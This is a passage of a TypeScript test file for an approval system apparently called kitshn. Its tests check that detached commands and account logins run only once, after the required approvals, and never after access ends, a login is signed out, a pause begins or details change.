  // kitshn keeps no value of a variable, so the caller sends this one again.
  const env = { env: { LEVEL: "private-value" } };
  await f.approve("owner", (await call(env)).askId);
  await f.settle();
  expect(started()).toBe(1);
  for (const table of ["request_operation_refs", "run_restarts"])
    expect(JSON.stringify(f.sql.exec("SELECT * FROM " + table).toArray())).not.toContain("private-value");
  expect(await call(env)).toMatchObject({ ok: true, data: { kind: "started" } });
  expect(started()).toBe(2);

  // The machine goes away before the last approval. The approvals wait for it, and the page says why.
  f.share(TWO);
  const [waits, late] = [(await call()).askId!, (await call({ cwd: "/tmp" })).askId!];
  f.sites.offline = true;
  await both(f, waits);
  await both(f, late);
  await expect
    .poll(() => f.view("owner", waits))
    .toMatchObject({ state: "ready", ran: "starts", why: expect.stringMatching("offline") });
  expect(started()).toBe(2);
  f.sites.offline = false;
  f.advance(60_000);
  await f.settle();
  await expect.poll(started).toBe(4);
  // Nothing is due any more.
  f.advance(HOUR / 4);
  await f.settle();
  expect(started()).toBe(4);
});

scenario("a share that ends before a detached command starts leaves nothing running", async (f) => {
  const sent = vi.spyOn(ConnectBridge.prototype, "startJob");
  putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
  const { askId } = await f.op("bot", "exec.run", { cardId: "box", argv: ["ls"], detach: true });
  f.sites.offline = true;
  await both(f, askId);
  await f.settle();
  f.share(TWO, { level: "view" });
  f.sites.offline = false;
  f.advance(60_000);
  await f.settle();
  expect(sent).not.toHaveBeenCalled();
});

/** Each kind of caller, and what becomes of its detached command. A kind without an entry does not compile. */
type Kind = Verifier | "site button";
const REPO = {
  verifier: "repo",
  externalId: "acme/shop",
  oidcRepoId: "777",
  oidcRunId: "1",
  oidcRunAttempt: "1",
  oidcEvent: "push",
  oidcRef: "refs/heads/main",
  oidcActor: "owner",
  oidcOwner: "acme",
};
const CALLERS: Record<Kind, { who: string; outcome: "starts" | "refused"; as?: object }> = {
  person: { who: "kim", outcome: "starts" },
  token: { who: "bot", outcome: "starts", as: { verifier: "token", externalId: "bot-client" } },
  place: { who: "studio", outcome: "starts", as: { verifier: "token", externalId: "studio.access" } },
  repo: { who: "shop", outcome: "starts", as: REPO },
  // Nobody can answer a visitor or a button later, and a connected client has no commands.
  everyone: { who: "everyone", outcome: "refused", as: { verifier: "everyone", externalId: "everyone" } },
  oauth: { who: "client", outcome: "refused", as: { verifier: "oauth", externalId: "client" } },
  proxy_token: { who: "proxy", outcome: "refused", as: { verifier: "proxy_token", externalId: "proxy" } },
  "site button": {
    who: "kim",
    outcome: "refused",
    as: { memberId: "kim", siteButton: { cardId: "tool", grantedBy: "owner" } },
  },
};
/** The machine "box" with a computer of its own, and an Action on it. */
const machineOf = (f: Fixture, clientId = "studio.access") => {
  const key = { kind: "public", publicKey: "x", fingerprint: "y" };
  const place = { machine: { clientId, key } } as JsonObject;
  putCard(f.sql, card("box", { roomId: "garden", capabilities: { place } }));
  putCard(
    f.sql,
    card("tool", { roomId: "garden", placeId: "box", capabilities: { actions: { x: command } } as never }),
  );
  putMember(f.sql, { kind: "leaf", id: "studio", verifier: "place", externalId: "box", body: {} });
};
const send = (f: Fixture, { who, as }: (typeof CALLERS)[Kind]) => {
  const input = { cardId: "tool", action: "x", detach: true };
  return as ? f.as(as, "action.run", input) : f.own(who, "action.run", input);
};

for (const [kind, caller] of Object.entries(CALLERS))
  scenario(`a detached command of each kind of caller starts, or nobody is asked: ${kind}`, async (f) => {
    const done = { code: 0, signal: null, stdout: "", stderr: "", truncated: false };
    const sent = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue(done);
    machineOf(f);
    if (caller.outcome === "starts" || kind === "site button") f.share(TWO, { who: caller.who });
    const asked = await send(f, caller);
    if (caller.outcome === "refused") {
      expect(asked).toMatchObject({ ok: false, error: { code: "refused" } });
      expect(f.requests()).toEqual([]);
      return;
    }
    expect(asked).toMatchObject({ ok: false, startsItself: true });
    await both(f, asked.askId);
    await expect.poll(() => sent.mock.calls.length).toBe(1);
    expect(f.requests()).toEqual(["consumed"]);
    expect(f.sql.exec("SELECT caller FROM jobs").toArray()).toEqual([{ caller: caller.who }]);
  });

const changes: Record<string, { kind: Kind; change: (f: Fixture) => void }> = {
  "another computer is the machine": { kind: "place", change: (f) => machineOf(f, "other.access") },
  "another token is the agent": {
    kind: "token",
    change: (f) =>
      putMember(f.sql, { kind: "leaf", id: "bot", verifier: "token", externalId: "other-client", body: {} }),
  },
};
for (const [what, { kind, change }] of Object.entries(changes))
  scenario(`a detached command does not start once ${what} that asked`, async (f) => {
    const sent = vi.spyOn(ConnectBridge.prototype, "startJob");
    machineOf(f);
    f.share(TWO, { who: CALLERS[kind].who });
    const asked = await send(f, CALLERS[kind]);
    f.sites.offline = true;
    await both(f, asked.askId);
    await f.settle();
    change(f);
    f.sites.offline = false;
    f.advance(60_000);
    await f.settle();
    expect(sent).not.toHaveBeenCalled();
    expect(f.requests()).not.toContain(null);
  });

describe("a detached command that waits for its machine", () => {
  const input = { cardId: "box", argv: ["ls"], detach: true };
  /** Kim asks with a login of their own, or an agent asks. Everybody approves while the machine is offline. */
  const waiting = async (f: Fixture, who: "kim" | "bot" = "kim") => {
    const done = { code: 0, signal: null, stdout: "", stderr: "", truncated: false };
    const sent = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue(done);
    f.sites.offline = false;
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    f.share(TWO, { who });
    const { askId } = await (who === "kim" ? f.own(who, "exec.run", input) : f.op(who, "exec.run", input));
    f.sites.offline = true;
    await both(f, askId);
    const page = () => f.view("owner", askId!);
    await expect.poll(page).toMatchObject({ state: "ready", why: expect.stringMatching("offline") });
    /** The machine is back, and kitshn tries again. */
    const back = async (after = 60_000) => {
      f.sites.offline = false;
      f.advance(after);
      await f.settle();
    };
    const open = () => f.requests().filter((closed) => closed === null).length;
    return { askId: askId!, page, back, open, started: () => sent.mock.calls.length };
  };

  for (const who of ["kim", "bot"] as const)
    scenario(`starts on exactly the approvals of its request: ${who}`, async (f) => {
      const { page, back, open, started } = await waiting(f, who);
      await back();
      await expect.poll(started).toBe(1);
      expect(await page()).toMatchObject({ state: "consumed", ran: "runs" });
      expect([f.requests(), open()]).toEqual([["consumed"], 0]);
      expect(f.sql.exec("SELECT caller FROM jobs").toArray()).toEqual([{ caller: who }]);
    });

  scenario("starts once when the alarm and the machine come together after a restart", async (f) => {
    const { started, open } = await waiting(f, "bot");
    f.restart();
    f.sites.offline = false;
    f.advance(60_000);
    const alarm = f.settle();
    f.cameOnline("box");
    f.cameOnline("box");
    await alarm;
    await expect.poll(started).toBe(1);
    f.advance(5 * 60_000);
    await f.settle();
    expect([started(), open()]).toEqual([1, 0]);
  });

  scenario("does not start on another share of its caller", async (f) => {
    const { started, back } = await waiting(f, "bot");
    f.unshare();
    f.grant("garden", "bot");
    await back();
    await back(5 * 60_000);
    expect(started()).toBe(0);
  });

  scenario("does not start on another share either when the machine connects twice", async (f) => {
    const { started, back } = await waiting(f, "bot");
    f.unshare();
    f.grant("garden", "bot");
    const reply = Promise.withResolvers<void>();
    vi.mocked(ConnectBridge.prototype.startJob).mockImplementationOnce(async () => {
      await reply.promise;
      return { code: 0, signal: null, stdout: "", stderr: "", truncated: false };
    });
    await back();
    await expect.poll(() => started() > 0 || !f.requests().includes(null)).toBe(true);
    f.cameOnline("box");
    f.advance(1000);
    await f.settle();
    reply.resolve();
    await back(5 * 60_000);
    expect(started()).toBeLessThanOrEqual(1);
  });

  scenario("keeps its input with combined approvals off, also through an ordinary request", async (f) => {
    f.unshare();
    putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
    f.flags.enabled = false;
    f.grant("garden", "bot", { asks: "owner" });
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    const call = () =>
      f.op("bot", "exec.run", {
        cardId: "box",
        argv: ["cat"],
        stdin: true,
        stdinByDefault: "drop",
        key: f.thumbprint,
      });
    const { askId } = await call();
    expect(
      await f.op("owner", "ask.answer", {
        askId,
        answer: "approve",
        duration: "once",
        targetScope: "card",
        opScope: "op",
      }),
    ).toMatchObject({ ok: true });
    const result = await call();
    expect(await f.opens(result.data)).toMatchObject({ ok: true, job: { spec: { stdin: true } } });
  });

  scenario("does not start when its hour ends during the last check", async (f) => {
    const { started, back } = await waiting(f, "bot");
    const real = ProductionKitshnV3.prototype as unknown as { requestHolds(): Promise<unknown> };
    const orig = real.requestHolds;
    const check = vi.spyOn(real, "requestHolds").mockImplementation(async function (this: typeof real) {
      f.advance(2000);
      return orig.call(this);
    });
    await back(HOUR - 1000);
    await expect.poll(() => check.mock.calls.length).toBeGreaterThan(0);
    await back(60000);
    expect(started()).toBe(0);
  });

  scenario("starts once when its caller sends it twice as the machine comes back", async (f) => {
    const { started, open } = await waiting(f, "bot");
    f.sites.offline = false;
    const call = () => f.op("bot", "exec.run", input);
    const retries = Promise.all([call(), call()]);
    f.cameOnline("box");
    await retries;
    await expect.poll(started).toBe(1);
    f.advance(60_000);
    await f.settle();
    expect(started()).toBe(1);
    expect(open()).toBeLessThanOrEqual(1);
  });

  scenario("does not call it started when the answer of the machine got lost", async (f) => {
    const { askId, started, back, page } = await waiting(f, "bot");
    vi.mocked(ConnectBridge.prototype.startJob).mockRejectedValue(new UnconfirmedJobRequest("lost reply"));
    await back();
    await expect.poll(page).toMatchObject({ ran: "unsure" });
    f.restart();
    await back(10 * 60_000);
    expect(started()).toBe(1);
    const read = await f.op("bot", "ask.read", { askId });
    expect(read.data.next).toMatch(/not known whether it started|has not started it yet/);
  });

  scenario("gets no input after the approvals, also when the caller got access meanwhile", async (f) => {
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    const call = (offers: object) =>
      f.op("bot", "exec.run", { cardId: "box", argv: ["cat"], key: f.thumbprint, ...offers });
    const asked = await call({ stdin: true, stdinByDefault: "drop" });
    expect(asked).toMatchObject({ withoutInput: true });
    const { askId } = asked;
    await both(f, askId);
    expect(await f.view("owner", askId!)).toMatchObject({ command: { input: "none" } });
    f.grant("garden", "bot");
    // What the command line sends once it knows.
    const answer = await call({ stdin: false });
    expect(answer).toMatchObject({ ok: true, data: { stdin: false } });
    expect(await f.opens(answer.data)).toMatchObject({ ok: true, job: { spec: { stdin: false } } });
  });

  scenario("waits on the same request from a second command line", async (f) => {
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    const call = (key: string) =>
      f.op("bot", "exec.run", {
        cardId: "box",
        argv: ["cat"],
        stdin: true,
        stdinByDefault: "drop",
        key,
      });
    const { askId } = await call("a".repeat(43));
    expect(askId).toBeDefined();
    expect(await call(f.thumbprint)).toMatchObject({ askId });
    expect(f.requests()).toEqual([null]);
    await both(f, askId);
    const answer = await call(f.thumbprint);
    expect(await f.opens(answer.data)).toMatchObject({ ok: true, job: { spec: { stdin: false } } });
  });

  scenario("does not call it started before the Session opens", async (f) => {
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    const call = () => f.op("bot", "exec.run", { cardId: "box", argv: ["ls"], key: f.thumbprint });
    const { askId } = await call();
    await both(f, askId);
    expect(await call()).toMatchObject({ ok: true });
    expect(await f.view("owner", askId!)).toMatchObject({ ran: "waits" });
    const read = await f.op("bot", "ask.read", { askId });
    expect(read.data.next).toMatch(/not known whether it started|has not started it yet/);
  });

  scenario("starts for a workflow run, which ends long before the approvals", async (f) => {
    const sent = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({
      code: 0,
      signal: null,
      stdout: "",
      stderr: "",
      truncated: false,
    });
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    f.share(TWO, { who: "shop" });
    const asked = await f.run("1", FILES, { name: "exec.run", input });
    expect(asked).toMatchObject({ startsItself: true });
    await both(f, asked.askId);
    await f.settle();
    await expect.poll(() => sent.mock.calls.length).toBe(1);
    expect(f.requests()).toEqual(["consumed"]);
  });

  scenario("owes a start again when the same request is ready once more", async (f) => {
    // A verification can run out while the machine is offline. The next one makes the request ready again.
    const { askId } = await waiting(f, "bot");
    const call = {
      op: "exec.run",
      input,
      caller: { memberId: "bot" as MemberId, plugin: null, preview: false },
      provenBy: "",
    };
    endRestart(f.sql, askId);
    expect(restartOf(f.sql, askId)?.due).toBeUndefined();
    oweRestart(f.sql, askId, call, Date.now());
    expect(restartOf(f.sql, askId)?.due).toBeDefined();
  });

  scenario("starts as soon as its machine connects again", async (f) => {
    const { started } = await waiting(f);
    f.sites.offline = false;
    f.cameOnline("box");
    await expect.poll(started).toBe(1);
  });

  const ends: Record<string, (f: Fixture, askId: string) => Promise<unknown>> = {
    "signed out": (f) => f.identity("kim", "logout", {}),
    "ended by itself": async (f) => f.advance(6 * 60_000),
    "was somebody else (This wasn't me)": async (f, id) => {
      // From another sign-in of Kim.
      f.advance(1000);
      const login = await f.post("kim", "/api/identity/capabilities", JSON.stringify({ version: 1 }));
      const { handle } = await login.json<{ handle: string }>();
      const closed = await f.post("kim", "/api/identity/disown", JSON.stringify({ requestId: id }), {
        "Kitshn-Login": handle,
      });
      expect(closed.status).toBe(200);
    },
    "took it back": async (f, askId) =>
      expect(await f.own("kim", "ask.cancel", { askId })).toMatchObject({ ok: true }),
    "lost it to an owner, who took it back": async (f, askId) =>
      expect(await f.own("owner", "ask.cancel", { askId })).toMatchObject({ ok: true }),
  };
  for (const [why, end] of Object.entries(ends))
    scenario(`never starts once the login that asked ${why}`, async (f) => {
      const { askId, back, open, started } = await waiting(f);
      await end(f, askId);
      await back();
      await back(HOUR / 4);
      expect([started(), open()]).toEqual([0, 0]);
      expect(f.sql.exec("SELECT 1 FROM jobs").toArray()).toEqual([]);
    });

  scenario("neither starts nor asks anew when somebody takes it back while kitshn starts it", async (f) => {
    const { askId, page, back, open, started } = await waiting(f);
    let taken: unknown;
    // kitshn sends the command itself, and somebody is faster than its check.
    const looks = vi
      .spyOn(ProductionKitshnV3.prototype as unknown as { lookUpNames(): Promise<void> }, "lookUpNames")
      .mockImplementation(async () => {
        looks.mockRestore();
        taken = await f.own("owner", "ask.cancel", { askId });
      });
    await back();
    const closed = (await page())!;
    await back(HOUR / 4);
    expect(taken).toMatchObject({ ok: true });
    expect([started(), open(), f.requests()]).toEqual([0, 0, ["cancelled"]]);
    expect(closed).toMatchObject({ state: "cancelled", takenBackBy: expect.any(String) });
    expect(closed).not.toHaveProperty("ran");
  });

  scenario("starts nothing when its login ends while the keys are read", async (f) => {
    const { back, started } = await waiting(f);
    const holds = vi
      .spyOn(ProductionKitshnV3.prototype as unknown as { requestHolds(): Promise<unknown> }, "requestHolds")
      .mockImplementation(async () => {
        await f.identity("kim", "logout", {});
        return () => true;
      });
    await back();
    expect(holds).toHaveBeenCalled();
    expect(started()).toBe(0);
  });

  scenario("asks once more when something changed, and the first page says so", async (f) => {
    const { page, back, open, started } = await waiting(f);
    // The page would now name another machine.
    putCard(f.sql, { ...card("box", { roomId: "garden", capabilities: { place: {} } }), name: "Other name" });
    await back();
    expect(await page()).toMatchObject({ ran: "refused", why: expect.stringMatching("new request waits") });
    for (let i = 0; i < 4; i++) await back(HOUR / 60);
    expect([started(), open(), f.requests().length]).toEqual([0, 1, 2]);
  });

  scenario("starts nothing during a Pause, and nothing after its hour", async (f) => {
    const { back, started } = await waiting(f, "bot");
    f.pause(true);
    await back();
    expect(started()).toBe(0);
    f.pause(false);
    await back(HOUR / 4);
    await expect.poll(started).toBe(1);
  });
  scenario("tries for an hour, also when nobody looked in the meantime", async (f) => {
    const { askId, back, started } = await waiting(f, "bot");
    f.pause(true);
    await back();
    f.pause(false);
    await back(HOUR + 60_000);
    await back(HOUR / 4);
    expect(started()).toBe(0);
    // The approvals still hold for the one who asked, who reads that they have to send it.
    const { data } = await f.op("bot", "ask.read", { askId });
    expect(data).toMatchObject({ state: "approved", nextAction: { kind: "retryExact" } });
    expect(await f.op("bot", "exec.run", input)).toMatchObject({ ok: true, data: { kind: "started" } });
    expect(started()).toBe(1);
  });
});

it("keeps a Session open only while kitshn prepares its check once, and then an error counts as no", async () => {
  vi.spyOn(console, "error").mockImplementation(() => {});
  const prepared = Promise.withResolvers<void>();
  const waits: Promise<unknown>[] = [];
  const again = vi.fn();
  let answer: () => boolean = () => {
    throw new Error("not prepared");
  };
  const kitshn = Object.assign(Object.create(ProductionKitshnV3.prototype), {
    holdsFailed: new Map(),
    ctx: {
      storage: { sql: { exec: () => ({ toArray: () => [], one: () => ({}) }) } },
      waitUntil: (work: Promise<unknown>) => waits.push(work),
    },
    deployRequests: () => ({ holds: () => answer(), prepare: () => prepared.promise }),
    endLooks: () => undefined,
    pushGrants: again,
  }) as { sessionHolds: Holds };
  const holds = () => kitshn.sessionHolds(allOf("request"), 0);
  expect([holds(), holds()]).toEqual([true, true]);
  expect(waits).toHaveLength(1);
  prepared.resolve();
  await Promise.all(waits);
  expect(again).toHaveBeenCalledOnce();
  // It is prepared now, so a second error is no excuse.
  expect([holds(), holds()]).toEqual([false, false]);
  answer = () => true;
  expect(holds()).toBe(true);
  answer = () => false;
  expect(holds()).toBe(false);
});

scenario("a command runs once after its approvals, whether one person gives them or two", async (f) => {
  const done = { code: 0, signal: null, stdout: "ok", stderr: "", truncated: false };
  const sent = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue(done);
  const at = { targetKind: "card", targetId: "box" } as const;
  const plain = {
    ...at,
    level: "control",
    ops: null,
    endsAt: null,
    asks: null,
    needsPasskey: false,
  } as const;
  putWire(f.sql, { ...plain, id: "jo-box", who: "jo" as MemberId });
  const ran = { ok: true, data: { kind: "done", stdout: "ok" } };
  let starts = 0;
  for (const requirements of [TWO, [approval("owner")]]) {
    f.share(requirements, at);
    const run = (more: object = {}) =>
      f.op("bot", "exec.run", { cardId: "box", argv: ["ls", "a b"], wait: true, ...more });
    const asked = await run();
    expect(await f.view("owner", asked.askId!)).toMatchObject({
      command: { argv: ["ls", "a b"], input: "none" },
    });
    if (requirements === TWO) await f.approve("jo", asked.askId);
    expect((await run()).askId).toBe(asked.askId);
    await f.approve("owner", asked.askId);
    expect(sent).toHaveBeenCalledTimes(starts);
    expect(await run()).toMatchObject(ran);
    expect(sent).toHaveBeenCalledTimes((starts += 1));
    const after = await f.view("owner", asked.askId!);
    expect(after).toMatchObject({ state: "consumed", ran: "well" });
    expect(JSON.stringify(after)).not.toContain('"ok"');
    // The approvals were for one run.
    expect((await run()).askId).not.toBe(asked.askId);

    // Without the share, its approvals start nothing.
    const late = await run({ cwd: "/tmp" });
    if (requirements === TWO) await f.approve("jo", late.askId);
    await f.approve("owner", late.askId);
    f.share(requirements, { ...at, level: "view" });
    expect(await run({ cwd: "/tmp" })).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(sent).toHaveBeenCalledTimes(starts);
  }
});

scenario("nobody is asked for two Actions to append at once", async (f) => {
  const ping = { kind: "http", title: "Ping", level: "use", url: "https://up.example.org/", method: "GET" };
  const input = { cardId: "api", append: { ping, pong: ping } };
  const asked = await f.op("bot", "actions.configure", input);
  if (asked.askId) {
    await both(f, asked.askId);
    expect((await f.op("bot", "actions.configure", input)).error?.message).toContain("Append exactly one");
  }
  expect(f.requests()).toEqual([]);
});

scenario("nobody is asked for a file of a Site that takes none", async (f) => {
  const file = {
    cardId: "site",
    id: "a".repeat(32),
    filename: "a.txt",
    contentType: "text/plain",
    sizeBytes: 5,
    sha256: await sha256("hello"),
  };
  const asked = await f.op("bot", "site.upload_add", file, "hello");
  if (asked.askId) {
    await both(f, asked.askId);
    expect((await f.op("bot", "site.upload_add", file, "hello")).error?.message).toContain("no Active Site");
  }
  expect(f.requests()).toEqual([]);
});

scenario("nobody is asked for a proxy on a Card that needs its machine route", async (f) => {
  const input = { cardId: "app", proxy: { baseUrl: "https://api.example.org" } };
  const asked = await f.op("bot", "proxy.configure", input);
  if (asked.askId) {
    await both(f, asked.askId);
    expect((await f.op("bot", "proxy.configure", input)).error?.message).toContain("keep the machine route");
  }
  expect(f.requests()).toEqual([]);
});

scenario("nobody is asked for a proxy whose key the caller reads only with approvals", async (f) => {
  putCard(f.sql, card("weather", { roomId: "garden" }));
  expect(
    await f.op("owner", "secrets.set", { cardId: "weather", key: "KEY", value: "fixture", preview: false }),
  ).toMatchObject({ ok: true });
  const input = {
    cardId: "weather",
    proxy: {
      baseUrl: "https://api.example.org",
      auth: { header: "x-api-key", key: "KEY" },
    },
  };
  const asked = await f.op("bot", "proxy.configure", input);
  if (asked.askId) {
    await both(f, asked.askId);
    expect(await f.op("bot", "proxy.configure", input)).toMatchObject({ ok: true });
    const { resolveProxy } = await import("../src/v3/kernel/proxy.ts");
    const resolved = await resolveProxy(
      {
        graph: loadGraph(f.sql),
        now: Date.now(),
        pauseMode: "off",
        reservedHosts: [],
        readSecret: async () => {
          throw Error("unexpected read");
        },
      },
      "owner" as MemberId,
      "weather",
      "GET",
    );
    expect(resolved).toMatchObject({
      ok: false,
      status: 403,
      message: expect.stringContaining("no longer reads"),
    });
  }
  expect(f.requests()).toEqual([]);
});

for (const what of ["pause", "unshare"] as const)
  scenario("a Card gets no repository when access ends while GitHub answers: " + what, async (f) => {
    f.grant(KITSHN_ROOM_ID, "jo");
    f.share(TWO, { targetId: KITSHN_ROOM_ID });
    const send = () => f.op("bot", "github.link_repo", { cardId: "api", repo: "acme/shop" });
    const asked = await send();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    let resolved = false;
    f.github.onResolve = () => {
      resolved = true;
      if (what === "pause") f.pause(true);
      else f.unshare();
    };
    const result = await send();
    expect(resolved).toBe(true);
    expect(
      Array.from(loadGraph(f.sql).cards.values()).find((c) => c.id === "api")?.capabilities.repo,
    ).toBeUndefined();
    expect(result.ok).toBe(false);
  });

describe("the accounts of an app under a share that needs two approvals", () => {
  const cardId = "seats";
  const accounts = {
    slots: [{ id: "max", provider: "anthropic", label: "Claude Max", required: true }],
    loginOp: "claude-accounts.login",
    authOrigins: ["https://claude.ai"],
  };
  const withSeats = (f: Fixture) => {
    f.sites.plugins = [
      {
        plugin: "claude-accounts",
        version: "1.0.0",
        external: true,
        capability: {},
        authOrigins: ["https://claude.ai"],
        ops: [
          { name: "claude-accounts.login", mode: "session", level: "control" },
          { name: "claude-accounts.logout", mode: "call", level: "control" },
        ],
      },
    ];
    f.restart();
    const capabilities = { accounts, "external:claude-accounts": {} };
    putCard(f.sql, card(cardId, { roomId: "garden", placeId: "box", capabilities: capabilities as never }));
    f.share(TWO, { who: "kim" });
  };
  const login = (f: Fixture, passkey: boolean) =>
    f.as({ memberId: "kim", passkey }, "accounts.login", { cardId, slotId: "max", key: f.thumbprint });

  const signIn = (f: Fixture, key: string, input: object = {}, memberId = "kim") =>
    f.as({ memberId, passkey: true }, "accounts.login", { cardId, slotId: "max", key, ...input });
  const seat = (f: Fixture, changes: object = {}, id = cardId) => {
    const capabilities = { accounts: { ...accounts, ...changes }, "external:claude-accounts": {} };
    putCard(f.sql, card(id, { roomId: "garden", placeId: "box", capabilities: capabilities as never }));
  };

  scenario("concurrent windows get just one Session", async (f) => {
    withSeats(f);
    const key = await jwkThumbprint(await exportSessionJwk((await newSessionKey()).publicKey));
    const a = await signIn(f, key);
    const b = await login(f, true);
    expect(b.askId).toBe(a.askId);
    await both(f, a.askId);
    // Both windows go on by themselves.
    const ask = { intent: null, requestedDuration: "once", labels: null, noAsk: false, repeats: true };
    const goesOn = (each: string) =>
      f.as({ memberId: "kim", passkey: true, ask }, "accounts.login", { cardId, slotId: "max", key: each });
    const answers = await Promise.all([goesOn(f.thumbprint), goesOn(key)]);
    expect(answers.filter((each) => each.ok)).toHaveLength(1);
    expect(f.requests().filter((state) => state === "consumed")).toHaveLength(1);
    expect(f.requests()).toEqual(["consumed"]);
  });

  scenario("a newly opened window of the same caller may use the approved login", async (f) => {
    withSeats(f);
    const key = await jwkThumbprint(await exportSessionJwk((await newSessionKey()).publicKey));
    const a = await signIn(f, key);
    await both(f, a.askId);
    const b = await login(f, true);
    expect(b.ok).toBe(true);
    expect(await f.opens(b.data)).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["consumed"]);
  });

  scenario("a different app, slot or caller cannot use the approvals", async (f) => {
    withSeats(f);
    const slots = [...accounts.slots, { ...accounts.slots[0]!, id: "other" }];
    seat(f, { slots });
    seat(f, { slots }, "second");
    f.shareAll([
      { id: "share", who: "kim", targetId: "garden", requirements: TWO },
      { id: "another", who: "bot", targetId: "garden", requirements: TWO },
    ]);
    const asked = await login(f, true);
    await both(f, asked.askId);
    for (const answer of [
      await signIn(f, f.thumbprint, { slotId: "other" }),
      await signIn(f, f.thumbprint, { cardId: "second" }),
      await signIn(f, f.thumbprint, {}, "bot"),
    ]) {
      expect(answer.ok).toBe(false);
      expect(answer.askId).not.toBe(asked.askId);
    }
    expect((await login(f, true)).ok).toBe(true);
  });

  for (const change of ["label", "provider", "loginOp", "machine"])
    scenario("approval ends on change of " + change, async (f) => {
      withSeats(f);
      const box = (key: string) =>
        putCard(
          f.sql,
          card("box", { roomId: "shed", capabilities: { place: { name: "box", machine: { key } } } }),
        );
      box("first");
      const asked = await login(f, true);
      await both(f, asked.askId);
      if (change === "machine") box("second");
      else if (change === "loginOp") {
        const loginOp = "claude-accounts.other";
        const plugin = f.sites.plugins![0] as { ops: object[] };
        plugin.ops.push({ name: loginOp, mode: "session", level: "control" });
        seat(f, { loginOp });
      } else seat(f, { slots: [{ ...accounts.slots[0]!, [change]: "changed" }] });
      const result = await login(f, true);
      expect(result.ok).toBe(false);
      expect(result.askId).not.toBe(asked.askId);
      expect(f.requests()).not.toContain("consumed");
    });

  scenario("no request when the manager has login but lacks logout", async (f) => {
    withSeats(f);
    (f.sites.plugins![0] as { ops: object[] }).ops.pop();
    const result = await f.as({ memberId: "kim" }, "accounts.logout", { cardId, slotId: "max" });
    expect(result.askId).toBeUndefined();
    expect(f.requests()).toEqual([]);
  });

  scenario("no request when the login op no longer serves Sessions", async (f) => {
    withSeats(f);
    (f.sites.plugins![0] as { ops: { mode: string }[] }).ops[0]!.mode = "call";
    const result = await login(f, true);
    expect(result.askId).toBeUndefined();
    expect(f.requests()).toEqual([]);
  });

  scenario("replacing all slots names the removed account", async (f) => {
    withSeats(f);
    const requested = await f.as({ memberId: "kim" }, "accounts.configure", {
      cardId,
      accounts: { slots: [] },
    });
    expect(requested.askId).toBeDefined();
    const decision = (await f.view("jo", requested.askId!))?.decision;
    expect(JSON.stringify(decision)).toContain("Claude Max");
  });

  scenario("ordinary and owner, identity turned off", async (f) => {
    withSeats(f);
    f.unshare();
    putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
    f.flags.enabled = false;
    f.grant("garden", "kim", { asks: "owner" });
    f.restart();
    const input = { cardId, slotId: "max", key: f.thumbprint };
    expect((await f.op("kim", "accounts.login", input)).error?.code).toBe("passkey");
    expect(f.asks()).toEqual([]);
    expect((await f.op("owner", "accounts.login", input)).error?.code).toBe("passkey");
    expect((await signIn(f, f.thumbprint, {}, "owner")).ok).toBe(true);
    const asked = await login(f, true);
    expect(asked.askId).toBeDefined();
    expect(asked.identityRequest).toBeUndefined();
    const once = { answer: "approve", duration: "once", targetScope: "card", opScope: "op" };
    expect((await f.op("owner", "ask.answer", { askId: asked.askId, ...once })).ok).toBe(true);
    expect((await login(f, false)).error?.code).toBe("passkey");
    expect((await login(f, true)).ok).toBe(true);
    expect((await login(f, true)).ok).toBe(false);
  });

  for (const change of ["label", "provider", "loginOp", "machine"])
    scenario("Pass checks " + change + " at Session open", async (f) => {
      withSeats(f);
      const box = (key: string) =>
        putCard(
          f.sql,
          card("box", { roomId: "shed", capabilities: { place: { name: "box", machine: { key } } } }),
        );
      box("first");
      const asked = await login(f, true);
      await both(f, asked.askId);
      const grant = await login(f, true);
      expect(grant.ok).toBe(true);
      if (change === "machine") box("second");
      else if (change === "loginOp") seat(f, { loginOp: "claude-accounts.other" });
      else seat(f, { slots: [{ ...accounts.slots[0]!, [change]: "changed" }] });
      expect((await f.opens(grant.data)).ok).toBe(false);
    });

  scenario("direct map dispatch fresh passkey with a request id", async (f) => {
    withSeats(f);
    const send = () =>
      f.as(
        {
          verifier: "person",
          externalId: "kim@example.com",
          passkey: true,
          issuedAt: Math.floor(Date.now() / 1000),
        },
        "accounts.login",
        { cardId, slotId: "max", key: f.thumbprint },
      );
    const asked = await send();
    expect(asked).toMatchObject({ ok: false, identityRequest: true });
    await both(f, asked.askId);
    const grant = await send();
    expect(grant).toMatchObject({ ok: true });
    expect(await f.opens(grant.data)).toMatchObject({ ok: true });
  });

  scenario("an expired passkey after both approvals leaves them for a fresh retry", async (f) => {
    withSeats(f);
    const now = () => Math.floor(Date.now() / 1000);
    const send = (issuedAt: number) =>
      f.as({ verifier: "person", externalId: "kim@example.com", passkey: true, issuedAt }, "accounts.login", {
        cardId,
        slotId: "max",
        key: f.thumbprint,
      });
    const then = now();
    const asked = await send(then);
    await both(f, asked.askId);
    f.advance(11 * 60_000);
    expect((await send(then)).error?.code).toBe("passkey");
    expect(f.requests()).toEqual([null]);
    expect((await send(now())).ok).toBe(true);
    expect(f.requests()).toEqual(["consumed"]);
  });

  scenario("no slot details without a share, card errors as on the base", async (f) => {
    withSeats(f);
    f.unshare();
    for (const passkey of [true, false]) {
      const send = (target: string, slotId: string) =>
        f.as({ memberId: "kim", passkey }, "accounts.login", { cardId: target, slotId, key: f.thumbprint });
      const result = await send(cardId, "max");
      expect(result.ok).toBe(false);
      expect(await send(cardId, "none")).toEqual(result);
      expect(result.error?.code).toBe("refused");
      expect((await send("absent", "none")).error?.code).toBe("not-found");
    }
    expect(f.requests()).toEqual([]);
  });

